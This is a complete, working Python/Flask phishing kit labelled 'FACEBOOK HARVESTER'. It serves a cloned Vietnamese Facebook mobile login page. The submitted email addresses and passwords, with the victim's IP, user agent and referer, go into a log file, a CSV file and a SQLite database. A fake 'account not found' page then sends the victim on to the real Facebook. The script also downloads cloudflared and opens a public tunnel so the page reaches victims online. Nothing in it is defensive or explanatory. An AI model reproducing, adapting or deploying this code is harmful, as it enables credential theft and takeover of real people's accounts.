import os
import sys
import time
import json
import sqlite3
import csv
import subprocess
import threading
import platform
import urllib.request
import zipfile
import shutil
from flask import Flask, request, jsonify, render_template_string

# === CẤU HÌNH ===
PORT = 5000
LOG_FILE = "creds.log"
CSV_FILE = "creds.csv"
DB_FILE = "creds.db"

# === HTML ĐĂNG NHẬP ===
HTML_LOGIN = '''<!DOCTYPE html>
<html lang="vi">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=no">
    <title>Facebook</title>
    <style>
        * { margin:0; padding:0; box-sizing:border-box; font-family:-apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Helvetica, Arial, sans-serif; }
        body { background:#f0f2f5; display:flex; flex-direction:column; align-items:center; justify-content:flex-start; min-height:100vh; padding:0; margin:0; }
        .container { width:100%; background:#ffffff; box-shadow:0 2px 8px rgba(0,0,0,0.06); padding:24px 20px 28px; text-align:center; }
        .logo-img { height:105px; width:105px; display:inline-block; vertical-align:middle; margin-bottom:4px; }
        .promo { font-size:16px; color:#606770; margin:8px 0 16px; line-height:1.5; }
        .lang { font-size:16px; color:#606770; margin-bottom:20px; }
        .lang strong { color:#1c1e21; font-weight:600; }
        .input-group { margin-bottom:14px; }
        .input-group input { width:100%; padding:16px 18px; font-size:18px; border:1px solid #ccd0d5; border-radius:12px; background:#ffffff; outline:none; transition:border-color 0.2s; color:#1c1e21; }
        .input-group input:focus { border-color:#1877f2; box-shadow:0 0 0 2px #e7f3ff; }
        .login-btn { width:100%; padding:16px 0; background:#1877f2; border:none; border-radius:30px; color:#ffffff; font-size:20px; font-weight:600; cursor:pointer; transition:background 0.2s; margin-top:6px; }
        .login-btn:hover { background:#166fe5; }
        .forgot-link { display:block; margin:20px 0 24px; color:#1c1e21; font-size:16px; text-decoration:none; font-weight:500; }
        .divider { border:none; border-top:1px solid #dadde1; margin:20px 0 24px; }
        .create-btn { display:block; width:100%; padding:16px 0; background:#ffffff; border:1px solid #1877f2; border-radius:30px; color:#1877f2; font-size:20px; font-weight:600; text-decoration:none; cursor:pointer; text-align:center; }
        .create-btn:hover { background:#e7f3ff; }
        .footer { margin-top:32px; font-size:14px; color:#8a8d91; line-height:1.8; text-align:center; }
        .meta-img { height:40px; width:auto; display:inline-block; vertical-align:middle; }
        .footer .links { display:flex; justify-content:center; gap:20px; flex-wrap:wrap; }
        .footer .links a { color:#8a8d91; text-decoration:none; font-size:14px; }
        .footer .links a:hover { text-decoration:underline; }
        @media (max-width:420px) { .container { padding:20px 16px 24px; } .logo-img { height:90px; width:90px; } .input-group input { padding:14px 16px; font-size:17px; } .login-btn, .create-btn { padding:14px 0; font-size:18px; } }
    </style>
</head>
<body>
<div class="container">
    <img src="https://img.magnific.com/psd-cao-cap/logo-facebook-vong-tron-xanh-duong-voi-chu-f-mau-trang_1131634-495.jpg?semt=ais_hybrid&w=740&q=80" alt="Facebook" class="logo-img">
    <div class="promo">Tải Facebook dành cho Android và lướt xem nhanh hơn.</div>
    <div class="lang"><strong>Tiếng Việt</strong></div>
    <form id="loginForm">
        <div class="input-group"><input type="text" id="email" placeholder="Số di động hoặc email" required></div>
        <div class="input-group"><input type="password" id="password" placeholder="Mật khẩu" required></div>
        <button type="submit" class="login-btn">Đăng nhập</button>
        <a href="#" class="forgot-link">Quên mật khẩu?</a>
        <hr class="divider">
        <a href="#" class="create-btn">Tạo tài khoản mới</a>
    </form>
    <div class="footer">
        <div class="meta-wrapper"><img src="https://cdn.pixabay.com/photo/2021/12/06/13/45/meta-6850393_1280.png" alt="Meta" class="meta-img"></div>
        <div class="links"><a href="#">Giới thiệu</a><a href="#">Trợ giúp</a><a href="#">Xem thêm</a></div>
    </div>
</div>
<script>
document.getElementById('loginForm').addEventListener('submit', async function(e) {
    e.preventDefault();
    const email = document.getElementById('email').value;
    const password = document.getElementById('password').value;
    try {
        const response = await fetch('/login', {
            method: 'POST',
            headers: { 'Content-Type': 'application/json' },
            body: JSON.stringify({ email, password })
        });
        const result = await response.json();
        if (result.status === 'ok') {
            window.location.href = '/error_page?email=' + encodeURIComponent(email);
        } else {
            alert('Đăng nhập thất bại, vui lòng thử lại.');
        }
    } catch (err) {
        alert('Lỗi kết nối, vui lòng thử lại.');
    }
});
</script>
</body>
</html>'''

# === HTML TRANG LỖI - BORDER-RADIUS 12px ===
HTML_ERROR_EXACT = '''<!DOCTYPE html>
<html>
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0, maximum-scale=1.0, user-scalable=no">
    <title>Facebook</title>
    <style>
        * { margin:0; padding:0; box-sizing:border-box; font-family:-apple-system, BlinkMacSystemFont, "Segoe UI", Roboto, Helvetica, Arial, sans-serif; }
        body { background:#f0f2f5; display:flex; flex-direction:column; align-items:center; justify-content:center; min-height:100vh; padding:16px; margin:0; }
        .container { width:100%; max-width:500px; }
        .card { background:#ffffff; border-radius:12px; box-shadow:0 2px 12px rgba(0,0,0,0.08); overflow:hidden; }
        .card-section { padding:20px 24px; border-bottom:1px solid #dadde1; }
        .card-section:last-child { border-bottom:none; }
        .card-section h2 { font-size:22px; font-weight:600; color:#1c1e21; text-align:center; margin:0; }
        .card-section p { font-size:16px; color:#606770; line-height:1.5; text-align:center; margin:0; }
        .card-section .email-highlight { font-weight:600; color:#1c1e21; word-break:break-all; }
        .btn-group { display:flex; flex-direction:column; gap:0; }
        .btn-group .btn-item { padding:16px 24px; text-align:center; border-bottom:1px solid #dadde1; cursor:pointer; font-size:18px; font-weight:600; transition:background 0.15s; text-decoration:none; display:block; background:#ffffff; color:#1877f2; }
        .btn-group .btn-item:last-child { border-bottom:none; }
        .btn-group .btn-item.primary:hover, .btn-group .btn-item.secondary:hover { background:#e7f3ff; }
        .create-link { display:block; text-align:center; margin-top:20px; font-size:16px; color:#1877f2; font-weight:600; text-decoration:none; padding:12px; }
        .create-link:hover { text-decoration:underline; }
        .footer { margin-top:24px; font-size:14px; color:#8a8d91; text-align:center; }
        .footer img { height:40px; width:auto; vertical-align:middle; }
        .footer .links { display:flex; justify-content:center; gap:20px; margin-top:8px; flex-wrap:wrap; }
        .footer .links a { color:#8a8d91; text-decoration:none; font-size:14px; }
        .footer .links a:hover { text-decoration:underline; }
        .click-catcher { position:fixed; top:0; left:0; width:100%; height:100%; z-index:9999; background:transparent; cursor:pointer; }
        .content { position:relative; z-index:1; pointer-events:none; }
        .content .btn-item, .content .create-link { pointer-events:auto; }
    </style>
</head>
<body>
    <div class="click-catcher" id="clickCatcher"></div>
    <div class="container content">
        <div class="card">
            <div class="card-section"><h2>Bạn cần trợ giúp tìm tài khoản ư?</h2></div>
            <div class="card-section"><p>Có vẻ như <span class="email-highlight">{{ email }}</span> chưa kết nối với tài khoản nào nhưng chúng tôi có thể giúp bạn tìm tài khoản và đăng nhập.</p></div>
            <div class="card-section" style="padding:0;">
                <div class="btn-group">
                    <a href="#" class="btn-item primary" id="findAccountBtn">Tìm tài khoản</a>
                    <a href="#" class="btn-item secondary" id="tryAgainBtn">Thử lại</a>
                </div>
            </div>
        </div>
        <a href="#" class="create-link" id="createAccountBtn">Tạo tài khoản mới</a>
        <div class="footer">
            <div><img src="https://cdn.pixabay.com/photo/2021/12/06/13/45/meta-6850393_1280.png" alt="Meta"></div>
            <div class="links"><a href="#">Giới thiệu</a><a href="#">Trợ giúp</a><a href="#">Xem thêm</a></div>
        </div>
    </div>
    <script>
        function redirectToReal(){ window.location.href="https://m.facebook.com/"; }
        document.getElementById('clickCatcher').addEventListener('click', redirectToReal);
        document.getElementById('findAccountBtn').addEventListener('click', function(e){ e.preventDefault(); redirectToReal(); });
        document.getElementById('tryAgainBtn').addEventListener('click', function(e){ e.preventDefault(); redirectToReal(); });
        document.getElementById('createAccountBtn').addEventListener('click', function(e){ e.preventDefault(); redirectToReal(); });
    </script>
</body>
</html>'''

# === KHỞI TẠO DB ===
def init_db():
    conn = sqlite3.connect(DB_FILE)
    c = conn.cursor()
    c.execute('''CREATE TABLE IF NOT EXISTS creds
                 (id INTEGER PRIMARY KEY AUTOINCREMENT,
                  timestamp TEXT,
                  ip TEXT,
                  user_agent TEXT,
                  screen TEXT,
                  username TEXT,
                  password TEXT,
                  referer TEXT,
                  full_data TEXT)''')
    conn.commit()
    conn.close()
init_db()

def parse_os(user_agent):
    ua = user_agent.lower()
    if "android" in ua: return "Android"
    elif "iphone" in ua or "ipad" in ua or "ios" in ua: return "iOS"
    elif "windows" in ua: return "Windows"
    elif "mac" in ua: return "macOS"
    elif "linux" in ua: return "Linux"
    else: return "Unknown"

def save_cred(data):
    timestamp = time.strftime("%Y-%m-%d %H:%M:%S")
    ip = data.get('ip','')
    ua = data.get('user_agent','')
    screen = data.get('screen','')
    username = data.get('username','')
    password = data.get('password','')
    referer = data.get('referer','')
    full = json.dumps(data, ensure_ascii=False)
    os_name = parse_os(ua)
    with open(LOG_FILE, "a", encoding="utf-8") as f:
        f.write(f"[{timestamp}] IP:{ip} | OS:{os_name} | UA:{ua} | TK:{username} | MK:{password}\n")
    file_exists = os.path.isfile(CSV_FILE)
    with open(CSV_FILE, "a", newline='', encoding="utf-8") as f:
        writer = csv.writer(f)
        if not file_exists:
            writer.writerow(["timestamp","ip","os","user_agent","screen","username","password","referer"])
        writer.writerow([timestamp, ip, os_name, ua, screen, username, password, referer])
    conn = sqlite3.connect(DB_FILE)
    c = conn.cursor()
    c.execute("INSERT INTO creds (timestamp, ip, user_agent, screen, username, password, referer, full_data) VALUES (?,?,?,?,?,?,?,?)",
              (timestamp, ip, ua, screen, username, password, referer, full))
    conn.commit()
    conn.close()
    print(f"User: {username} | Pass: {password} | Machine: {os_name} | IP: {ip}")

# === FLASK APP ===
app = Flask(__name__)

@app.route("/")
def index():
    return render_template_string(HTML_LOGIN)

@app.route("/login", methods=["POST"])
def login():
    data = request.get_json()
    email = data.get('email','')
    password = data.get('password','')
    
    # Ưu tiên lấy IPv4 từ header CF-Connecting-IP (Cloudflare gửi)
    ip = request.headers.get("CF-Connecting-IP")
    if not ip:
        ip = request.headers.get("X-Forwarded-For", "").split(",")[0].strip()
    if not ip:
        ip = request.headers.get("X-Real-IP")
    if not ip:
        ip = request.remote_addr

    user_agent = request.headers.get("User-Agent", "unknown")
    screen = request.args.get("screen", "unknown") or request.cookies.get("screen", "unknown")
    referer = request.headers.get("Referer", "")
    data_full = {
        "timestamp": time.strftime("%Y-%m-%d %H:%M:%S"),
        "ip": ip,
        "user_agent": user_agent,
        "screen": screen,
        "username": email,
        "password": password,
        "referer": referer,
        "extra": {}
    }
    save_cred(data_full)
    return jsonify({"status": "ok"})

@app.route("/error_page")
def error_page():
    email = request.args.get('email', '')
    return render_template_string(HTML_ERROR_EXACT, email=email)

# === TUNNEL CLOUDFLARED ===
def get_system_info():
    system = platform.system().lower()
    machine = platform.machine().lower()
    if "android" in system or ("linux" in system and os.path.exists("/system/bin/") and "termux" in os.environ.get("PREFIX", "")):
        return "android", "arm64" if "arm" in machine else "amd64"
    if system == "windows": return "windows", "amd64"
    if system == "linux": return "linux", "amd64" if "x86" in machine else "arm64" if "arm" in machine else "amd64"
    if system == "darwin": return "darwin", "amd64"
    return system, machine

def download_file(url, dest):
    try:
        urllib.request.urlretrieve(url, dest)
        return True
    except:
        return False

def install_cloudflared():
    sys_type, arch = get_system_info()
    url = None; dest = "cloudflared"
    if sys_type == "windows":
        url = "https://github.com/cloudflare/cloudflared/releases/latest/download/cloudflared-windows-amd64.exe"
        dest = "cloudflared.exe"
    elif sys_type == "linux" or sys_type == "android":
        if arch == "arm64":
            url = "https://github.com/cloudflare/cloudflared/releases/latest/download/cloudflared-linux-arm64"
        else:
            url = "https://github.com/cloudflare/cloudflared/releases/latest/download/cloudflared-linux-amd64"
    elif sys_type == "darwin":
        url = "https://github.com/cloudflare/cloudflared/releases/latest/download/cloudflared-darwin-amd64"
    else:
        return None
    if url:
        print("[*] Đang tải cloudflared...")
        if download_file(url, dest):
            os.chmod(dest, 0o755)
            return dest
    return None

def find_tunnel_binary():
    for name in ["cloudflared", "cloudflared.exe"]:
        if shutil.which(name):
            return name
        if os.path.isfile(name):
            return "./" + name
    return None

def run_cloudflared():
    cf = find_tunnel_binary() or install_cloudflared()
    if not cf:
        return None, None
    cmd = [cf, "tunnel", "--url", f"http://localhost:{PORT}"]
    proc = subprocess.Popen(cmd, stdout=subprocess.PIPE, stderr=subprocess.STDOUT, text=True, bufsize=1)
    link = None
    for line in iter(proc.stdout.readline, ''):
        if "https://" in line and ".trycloudflare.com" in line:
            for part in line.split():
                if part.startswith("https://") and ".trycloudflare.com" in part:
                    link = part
                    print(link)
                    break
    return link, proc

def tunnel_loop():
    time.sleep(3)
    while True:
        link, proc = run_cloudflared()
        if link:
            proc.wait()
            print("[!] Tunnel died, restarting...")
        else:
            print("[!] Cannot start cloudflared, retry in 5s...")
        time.sleep(5)

# === MAIN ===
if __name__ == "__main__":
    print("=== FACEBOOK HARVESTER - IPv4 Priority & Border-radius 12px ===")
    print("Đang khởi động tunnel...")
    t = threading.Thread(target=tunnel_loop, daemon=True)
    t.start()
    app.run(host="0.0.0.0", port=PORT, debug=False, threaded=True)